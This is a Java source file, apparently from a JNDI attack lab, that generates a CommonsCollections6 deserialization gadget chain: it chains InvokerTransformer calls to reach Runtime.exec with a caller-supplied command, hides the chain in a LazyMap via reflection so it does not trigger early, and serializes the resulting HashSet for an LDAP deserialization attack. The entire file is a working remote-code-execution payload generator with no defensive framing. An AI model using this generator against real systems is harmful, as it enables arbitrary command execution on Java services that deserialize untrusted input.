package com.jndilab.attack;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;

import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.util.HashMap;
import java.util.HashSet;
import java.util.Map;

/**
 * Generates CommonsCollections6 gadget chain for LDAP deserialization attack.
 *
 * Gadget chain (CC6):
 *   java.util.HashSet.readObject()
 *     → HashMap.put()
 *       → TiedMapEntry.hashCode()
 *         → TiedMapEntry.getValue()
 *           → LazyMap.get()
 *             → ChainedTransformer.transform()
 *               → InvokerTransformer.transform()
 *                 → Runtime.exec()
 */
public class GadgetGenerator {

    /**
     * Generate a serialized CC6 payload that executes the given command.
     */
    public static byte[] generate(String command) throws Exception {
        // Build the transformer chain
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod",
                        new Class[]{String.class, Class[].class},
                        new Object[]{"getRuntime", new Class[0]}),
                new InvokerTransformer("invoke",
                        new Class[]{Object.class, Object[].class},
                        new Object[]{null, new Object[0]}),
                new InvokerTransformer("exec",
                        new Class[]{String.class},
                        new Object[]{command})
        };

        ChainedTransformer chain = new ChainedTransformer(transformers);

        // Use a placeholder, then set the real chain via reflection
        // to avoid triggering during construction
        Map innerMap = new HashMap();
        Map lazyMap = LazyMap.decorate(innerMap, new ConstantTransformer("placeholder"));

        TiedMapEntry entry = new TiedMapEntry(lazyMap, "foo");

        HashSet set = new HashSet(1);
        set.add(entry);

        // Clear the map to remove the entry we just added
        lazyMap.clear();

        // Replace placeholder with real chain
        Field factoryField = LazyMap.class.getDeclaredField("factory");
        factoryField.setAccessible(true);
        factoryField.set(lazyMap, chain);

        // Serialize
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(baos);
        oos.writeObject(set);
        oos.close();

        return baos.toByteArray();
    }
}
